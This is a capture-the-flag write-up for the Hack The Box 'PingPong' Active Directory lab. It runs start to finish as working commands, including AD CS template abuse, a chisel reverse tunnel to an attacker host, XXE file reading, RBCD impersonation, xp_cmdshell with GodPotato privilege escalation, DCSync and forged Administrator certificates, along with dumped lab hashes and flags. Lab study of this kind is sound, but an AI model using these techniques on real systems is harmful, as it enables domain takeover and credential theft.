# Wrote PingPong-Writeup.md
# Hack The Box - PingPong (Hard, Windows / Multi-Forest AD)

Target: `10.129.71.140`
Forests: `ping.htb` (DC1) and `pong.htb` (DC2, internal-only)
Starting credentials (assume-breach): `ping.htb\c.roberts : AssumedBreach123`

## Flags

| Flag | Path | Value |
|------|------|-------|
| User | `C:\Users\c.carlssen\Desktop\user.txt` (DC2) | `c5dcd4ea3227d8bc9c32ce67d78e437c` |
| Root | `C:\Users\Administrator\Desktop\root.txt` (DC1) | `6f3dd16450d8c23f9e32eef7d151c5d5` |

## Attack Chain

```
ESC13 (TemporaryWinRM) -> WinRM on DC1 as c.roberts
  -> chisel pivot into 192.168.2.0/24
  -> cross-realm Kerberos to pong.htb
  -> gMSA Managers group scope flip (Global -> Universal -> Domain Local)
  -> read Pong_gMSA$ password, derive AES256 key (RC4 disabled)
  -> JEA restricted endpoint -> XML XXE file read
  -> recover c.carlssen credentials
  -> WinRM to DC2 -> user.txt
  -> RBCD (Pong_gMSA$ -> svc_sql) -> MSSQL as c.adam
  -> xp_cmdshell as pong\svc_sql -> GodPotato -> local admin on DC2
  -> DCSync R.Martinelli
  -> ESC4 (SmartcardAuthentication) -> ESC1
  -> certificate as Administrator@ping.htb -> DC1 Administrator -> root.txt
```

## 1. Reconnaissance

```bash
nmap -sC -sV -p- --min-rate 3000 -T4 10.129.71.140
```

Key results:

- `22/tcp` OpenSSH
- `53/tcp` DNS
- `88/tcp` Kerberos
- `135/tcp`, `139/tcp`, `445/tcp` RPC/SMB
- `389/tcp`, `636/tcp`, `3268/tcp`, `3269/tcp` LDAP/LDAPS/GC
- `464/tcp` kpasswd
- `2179/tcp` Hyper-V VM connection (`vmrdp`)
- `5985/tcp` WinRM
- `9389/tcp` .NET Message Framing
- Multiple high RPC ports

The LDAPS certificate SANs reveal `dc1.ping.htb`, `ping.htb`, `DC1`.
SMB reports `NTLM: False`, so all authentication must be Kerberos.
The host clock was about `+7h58m` ahead of the attacking VM.

Hosts:

```bash
echo '10.129.71.140 ping.htb dc1.ping.htb DC1' >> /etc/hosts
```

## 2. Kerberos and Clock Setup

Because of the clock skew, every Kerberos call was wrapped with a fake time
offset. A small wrapper was used:

```bash
cat > /tmp/ft.sh <<'EOF'
#!/bin/bash
exec env TZ=UTC faketime "$(date -u -d '+7 hours 58 minutes 40 seconds' '+%Y-%m-%d %H:%M:%S')" "$@"
EOF
chmod +x /tmp/ft.sh
```

`/etc/krb5.conf`:

```ini
[libdefaults]
 default_realm = PING.HTB
 dns_lookup_kdc = false
 dns_lookup_realm = false
 dns_canonicalize_hostname = false
 canonicalize = false
 rdns = false
 udp_preference_limit = 1
[realms]
 PING.HTB = { kdc = 10.129.71.140 }
 PONG.HTB = { kdc = 127.0.0.1 }
[domain_realm]
 .ping.htb = PING.HTB
 .pong.htb = PONG.HTB
```

Initial TGT:

```bash
ft.sh impacket-getTGT 'ping.htb/c.roberts:AssumedBreach123' -dc-ip 10.129.71.140
```

## 3. ESC13 - Certificate Template Abuse

AD CS enumeration:

```bash
KRB5CCNAME=c.roberts.ccache ft.sh certipy-ad find \
  -u c.roberts@ping.htb -k -no-pass \
  -dc-ip 10.129.71.140 -target dc1.ping.htb \
  -vulnerable -stdout
```

The template `TemporaryWinRM` was published on `ping-DC1-CA`, enrollable by
`Domain Users`, with an issuance policy linked to `TempWinRMAccess`. Enrolling
and authenticating causes the KDC to place `TempWinRMAccess` in the PAC.

```bash
KRB5CCNAME=c.roberts.ccache ft.sh certipy-ad req \
  -u c.roberts@ping.htb -k -no-pass \
  -dc-ip 10.129.71.140 -dc-host dc1.ping.htb \
  -target dc1.ping.htb -target-ip 10.129.71.140 \
  -ca ping-DC1-CA -template TemporaryWinRM \
  -upn c.roberts@ping.htb
```

`-dc-host` was needed because the CA's RPC endpoint mapper otherwise pointed at
the unreachable internal address `192.168.2.1`.

PKINIT authentication:

```bash
rm -f c.roberts.ccache
KRB5CCNAME=c.roberts_pw.ccache ft.sh certipy-ad auth \
  -pfx c.roberts.pfx -dc-ip 10.129.71.140 \
  -domain ping.htb -username c.roberts
```

This produced a TGT whose PAC contains `TempWinRMAccess`, plus the NT hash:

```
c.roberts NT: 2475be69d40e815588a85fd89c7a439d
```

WinRM on DC1:

```bash
KRB5_CONFIG=/tmp/krb5.conf KRB5CCNAME=c.roberts.ccache \
  ft.sh evil-winrm -i dc1.ping.htb -r PING.HTB -K c.roberts.ccache
```

## 4. Pivot into pong.htb

`dc2.pong.htb` (`192.168.2.2`) sits behind a Hyper-V internal switch. A chisel
reverse tunnel was started from DC1.

Download matching chisel binaries (v1.11.4), then on DC1:

```powershell
Start-Process -FilePath C:/Users/C.Roberts/chisel2.exe `
  -ArgumentList @("client","http://10.10.14.55:8888",
    "R:1080:socks",
    "R:18888:192.168.2.2:88",
    "R:1389:192.168.2.2:389",
    "R:1445:192.168.2.2:445",
    "R:15985:192.168.2.2:5985",
    "R:11433:192.168.2.2:1433") -WindowStyle Hidden
```

Local bridges were created with `socat`:

```bash
socat TCP-LISTEN:88,fork,reuseaddr TCP:127.0.0.1:18888 &
socat TCP-LISTEN:389,fork,reuseaddr TCP:127.0.0.1:1389 &
socat TCP-LISTEN:445,fork,reuseaddr TCP:127.0.0.1:1445 &
socat TCP-LISTEN:5985,fork,reuseaddr TCP:127.0.0.1:15985 &
socat TCP-LISTEN:1433,fork,reuseaddr TCP:127.0.0.1:11433 &
```

`dc2.pong.htb` was initially mapped to `127.0.0.1` for standard-port tools.
For operations needing dynamic RPC ports (DCSync), the original SOCKS proxy was
used with `proxychains` and `dc2.pong.htb` mapped to `192.168.2.2`.

Cross-realm Kerberos:

```bash
# 1. Referral TGT for krbtgt/PONG.HTB issued by the PING KDC
KRB5CCNAME=c.roberts.ccache ft.sh impacket-getST \
  -k -no-pass -dc-ip 10.129.71.140 \
  -spn 'krbtgt/PONG.HTB' 'ping.htb/c.roberts'

# 2. Service ticket from the PONG KDC
KRB5CCNAME='c.roberts@krbtgt_PONG.HTB@PING.HTB.ccache' \
  ft.sh impacket-getST -k -no-pass -dc-ip 127.0.0.1 \
  -spn 'ldap/dc2.pong.htb' 'pong.htb/c.roberts@PING.HTB'
```

The ccaches were merged with an impacket `CCache` script.

## 5. pong.htb Enumeration

`bloodyAD` was used because it performs GSSAPI sign+seal over plain LDAP:

```bash
KRB5CCNAME=all.ccache ft.sh bloodyAD -d pong.htb -u c.roberts -k \
  --host dc2.pong.htb get search \
  --filter '(objectClass=user)' --attr sAMAccountName,memberOf
```

Interesting objects:

- `gMSA Managers` group, owner `PING\IT`
- `Pong_gMSA$` gMSA, described as a JEA-enabled gMSA on DC1
- `svc_sql`, service account used by MSSQL
- `R.Martinelli`, foreign security principal in `ping.htb\CA Managers`

## 6. gMSA Managers Scope Flip

Global groups reject foreign-forest SIDs. The group was converted to Domain
Local in two steps. Since c.roberts only had implicit owner rights (WRITE_DAC),
`GenericAll` was first granted on the group.

```bash
G='CN=gMSA Managers,CN=Users,DC=pong,DC=htb'
SID='S-1-5-21-750635624-2058721901-1932338391-2617'

ft.sh bloodyAD -d pong.htb -u c.roberts -k --host dc2.pong.htb \
  add genericAll "$G" "$SID"

ft.sh bloodyAD -d pong.htb -u c.roberts -k --host dc2.pong.htb \
  set object "$G" groupType -v -2147483640   # Global -> Universal
ft.sh bloodyAD -d pong.htb -u c.roberts -k --host dc2.pong.htb \
  set object "$G" groupType -v -2147483644   # Universal -> Domain Local

ft.sh bloodyAD -d pong.htb -u c.roberts -k --host dc2.pong.htb \
  add groupMember "$G" "$SID"
```

Fresh TGT/referral/LDAP tickets were then requested so the new membership was
reflected in the authorization data.

## 7. gMSA Password and AES256 Key

```bash
KRB5CCNAME=all2.ccache ft.sh bloodyAD -d pong.htb -u c.roberts -k \
  --host dc2.pong.htb get object \
  'CN=Pong_gMSA,CN=Managed Service Accounts,DC=pong,DC=htb' \
  --attr msDS-ManagedPassword
```

The raw `MSDS-MANAGEDPASSWORD_BLOB` was 548 bytes:

- `CurrentPasswordOffset = 16`
- `PreviousPasswordOffset = 274`
- current password: 256 random bytes (128 UTF-16LE code units)

NT hash: `ddaefdc9add0e45601ce21583f3d8eda`

RC4 was disabled on `pong.htb`, so an AES256 key was required. The managed
password is converted from UTF-16LE to UTF-8 before `string_to_key`:

```python
from impacket.krb5.crypto import string_to_key
from impacket.krb5.constants import EncryptionTypes

raw = open('gmsa_pw.bin','rb').read()          # 256 bytes
salt = 'PONG.HTBhostpong_gmsa.pong.htb'
pwd = raw.decode('utf-16-le','replace').encode('utf-8')

aes256 = string_to_key(
    EncryptionTypes.aes256_cts_hmac_sha1_96.value, pwd, salt
).contents.hex()
```

Result:

```
AES256: 056576eb8c44f358953e84546f1fc05c3fe52f340df094e2f96b04990d4657bb
```

```bash
ft.sh impacket-getTGT 'pong.htb/Pong_gMSA$' \
  -aesKey 056576eb8c44f358953e84546f1fc05c3fe52f340df094e2f96b04990d4657bb \
  -dc-ip 127.0.0.1
```

## 8. JEA XXE - Recovering c.carlssen Credentials

A reverse cross-realm chain was built for `Pong_gMSA$`:

```bash
# PONG TGT -> referral TGT for PING
KRB5CCNAME=gmsa_pong.ccache ft.sh impacket-getST \
  -k -no-pass -dc-ip 127.0.0.1 \
  -spn 'krbtgt/PING.HTB' 'pong.htb/Pong_gMSA$'

# Referral -> HTTP/dc1.ping.htb
KRB5CCNAME='Pong_gMSA$@krbtgt_PING.HTB@PONG.HTB.ccache' \
  ft.sh impacket-getST -k -no-pass -dc-ip 10.129.71.140 \
  -spn 'HTTP/dc1.ping.htb' 'ping.htb/Pong_gMSA$@PONG.HTB'
```

The JEA endpoint `restricted` was accessed with `pypsrp`. Two important
settings: use the `HTTP` service (not the default `host`) and override the
hostname so the SPN is `HTTP/dc1.ping.htb`.

```python
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

wsman = WSMan(
    'dc1.ping.htb', auth='kerberos', ssl=False, port=5985,
    cert_validation=False,
    negotiate_service='HTTP',
    negotiate_hostname_override='dc1.ping.htb',
)
with wsman, RunspacePool(wsman, configuration_name='restricted') as pool:
    ps = PowerShell(pool)
    ps.add_script(script)
    ps.invoke()
```

The restricted runspace blocks most file cmdlets, but
`[System.Xml.XmlDocument]::new()` is allowed and resolves `file://` SYSTEM
entities. The payload used for arbitrary file read:

```powershell
$path = "C:/Users/Pong_gMSA$/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt"
$xml = @"
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY exfil SYSTEM "file:///$path">]>
<root>&exfil;</root>
"@
$x = [System.Xml.XmlDocument]::new()
$x.LoadXml($xml)
$x.DocumentElement.InnerText
```

The PSReadLine history contained a credential construction:

```
pong\c.carlssen : A()DUJ!@414
```

## 9. DC2 Access and user.txt

```bash
ft.sh impacket-getTGT 'pong.htb/c.carlssen:A()DUJ!@414' -dc-ip 127.0.0.1
KRB5_CONFIG=/tmp/krb5.conf KRB5CCNAME=c.carlssen.ccache \
  ft.sh evil-winrm -i dc2.pong.htb -r PONG.HTB -K c.carlssen.ccache
```

```powershell
type C:\Users\c.carlssen\Desktop\user.txt
c5dcd4ea3227d8bc9c32ce67d78e437c
```

## 10. RBCD, MSSQL, GodPotato

c.carlssen had `GenericWrite` over `svc_sql`. RBCD was configured with the
already-controlled `Pong_gMSA$` as the source:

```bash
ft.sh bloodyAD -d pong.htb -u c.carlssen -k --host dc2.pong.htb \
  add rbcd 'CN=svc_sql,OU=Service Accounts,DC=pong,DC=htb' 'Pong_gMSA$'
```

S4U2Self + S4U2Proxy to impersonate `c.adam` (Database Admins):

```bash
KRB5CCNAME=gmsa_pong.ccache ft.sh impacket-getST \
  -spn 'mssqlsvc/dc2.pong.htb' -impersonate c.adam \
  -k -no-pass -dc-ip 127.0.0.1 'pong.htb/Pong_gMSA$'
```

MSSQL as c.adam:

```bash
KRB5CCNAME='c.adam@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache' \
  ft.sh impacket-mssqlclient -k dc2.pong.htb -no-pass
```

```sql
enable_xp_cmdshell
xp_cmdshell whoami
-- pong\svc_sql
```

GodPotato was uploaded over WinRM (DC2 had no route back to the attack box) to
`C:\ProgramData\gp.exe` and granted `Everyone:RX`:

```python
from pypsrp.client import Client
client = Client('dc2.pong.htb', ssl=False, port=5985, auth='kerberos',
                cert_validation=False, negotiate_service='HTTP',
                negotiate_hostname_override='dc2.pong.htb')
client.copy('/tmp/GodPotato-NET4.exe', 'C:\\ProgramData\\gp.exe')
client.execute_ps('icacls C:/ProgramData/gp.exe /grant Everyone:RX')
```

GodPotato via MSSQL. Note: impacket-mssqlclient has a built-in `xp_cmdshell`
shorthand that wraps the rest of the line itself, so the command must not be
wrapped in SQL quotes:

```
xp_cmdshell C:\ProgramData\gp.exe -cmd "whoami"
-- nt authority\system

xp_cmdshell C:\ProgramData\gp.exe -cmd "net localgroup Administrators pong\c.carlssen /add"
```

This made c.carlssen a local administrator on DC2.

## 11. DCSync R.Martinelli

DRSUAPI needs dynamic RPC ports, so `secretsdump` was run through the original
SOCKS proxy. `faketime` and `proxychains` were combined in one `LD_PRELOAD`:

```bash
FAKE=$(date -u -d '+7 hours 58 minutes 40 seconds' '+%Y-%m-%d %H:%M:%S')

TZ=UTC FAKETIME="@$FAKE" \
PROXYCHAINS_CONF_FILE=/tmp/proxychains.conf \
LD_PRELOAD="/usr/lib/x86_64-linux-gnu/libproxychains.so.4 /usr/lib/x86_64-linux-gnu/faketime/libfaketime.so.1" \
KRB5CCNAME=c.carlssen.ccache \
impacket-secretsdump -k -no-pass -dc-ip 192.168.2.2 \
  'pong.htb/c.carlssen@dc2.pong.htb' -just-dc-user R.Martinelli
```

Results:

```
R.Martinelli NT:     d60fc26a0569b953a5cebd1392232630
R.Martinelli AES256: 61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98
```

## 12. ESC4 -> ESC1 -> Administrator@ping.htb

R.Martinelli was a foreign security principal in `ping.htb\CA Managers`. A
fresh TGT was obtained with the AES256 key and a cross-realm chain was built
back to PING (referral -> `ldap/dc1.ping.htb`).

The `SmartcardAuthentication` template was modified as R.Martinelli:

```bash
T='CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb'

ft.sh bloodyAD -d ping.htb -u r.martinelli -k --host dc1.ping.htb \
  set object "$T" msPKI-Certificate-Name-Flag -v 1

ft.sh bloodyAD -d ping.htb -u r.martinelli -k --host dc1.ping.htb \
  set object "$T" msPKI-Enrollment-Flag -v 0

ft.sh bloodyAD -d ping.htb -u r.martinelli -k --host dc1.ping.htb \
  add genericAll "$T" 'S-1-5-21-750635624-2058721901-1932338391-2617'
```

This turned the template into an ESC1 target and granted c.roberts enroll
rights. A certificate for `Administrator@ping.htb` was requested:

```bash
KRB5CCNAME=c.roberts.ccache ft.sh certipy-ad req \
  -u c.roberts@ping.htb -k -no-pass \
  -dc-ip 10.129.71.140 -dc-host dc1.ping.htb \
  -target dc1.ping.htb -target-ip 10.129.71.140 \
  -ca ping-DC1-CA -template SmartcardAuthentication \
  -upn Administrator@ping.htb \
  -sid 'S-1-5-21-750635624-2058721901-1932338391-500'
```

PKINIT:

```bash
ft.sh certipy-ad auth -pfx administrator.pfx \
  -dc-ip 10.129.71.140 -domain ping.htb -username Administrator
```

Administrator NT hash:

```
63905deb12b527aadfdbc26d3f423eff
```

WinRM as domain Administrator:

```bash
KRB5_CONFIG=/tmp/krb5.conf KRB5CCNAME=administrator.ccache \
  ft.sh evil-winrm -i dc1.ping.htb -r PING.HTB -K administrator.ccache
```

```powershell
whoami
ping\administrator
type C:\Users\Administrator\Desktop\root.txt
6f3dd16450d8c23f9e32eef7d151c5d5
```

## 13. Troubleshooting Notes

- **Clock skew:** the DC was ~7h58m ahead; every Kerberos command needed
  `faketime`. Setting the system clock was reverted by the sandbox within
  seconds, so per-command faketime was used.
- **krb5.conf syntax:** one-line realm braces caused KDC lookup failures;
  canonical multi-line `[realms]` sections fixed it.
- **GSSAPI SPN:** pypsrp defaults to the `host` service. Set
  `negotiate_service='HTTP'` and `negotiate_hostname_override` to get
  `HTTP/dc1.ping.htb`. `dns_canonicalize_hostname = false` prevents the DC
  from canonicalizing the SPN to `host/ping.htb`.
- **gMSA AES keys:** RC4 is disabled, so the NT hash is useless for Kerberos.
  The managed password must be decoded from UTF-16LE with replacement and
  re-encoded as UTF-8 before `string_to_key`, with salt
  `<REALM>host<account-without-$>.<domain>`.
- **Owner != write property:** being the owner of the gMSA Managers group only
  grants implicit WRITE_DAC. `GenericAll` had to be added before `groupType`
  could be changed.
- **mssqlclient shorthand:** its `xp_cmdshell` command wraps the remainder of
  the line itself; adding SQL quotes produces syntax errors.
- **Chisel version mismatch:** use identical client/server versions; mismatched
  builds silently fail to establish forwards.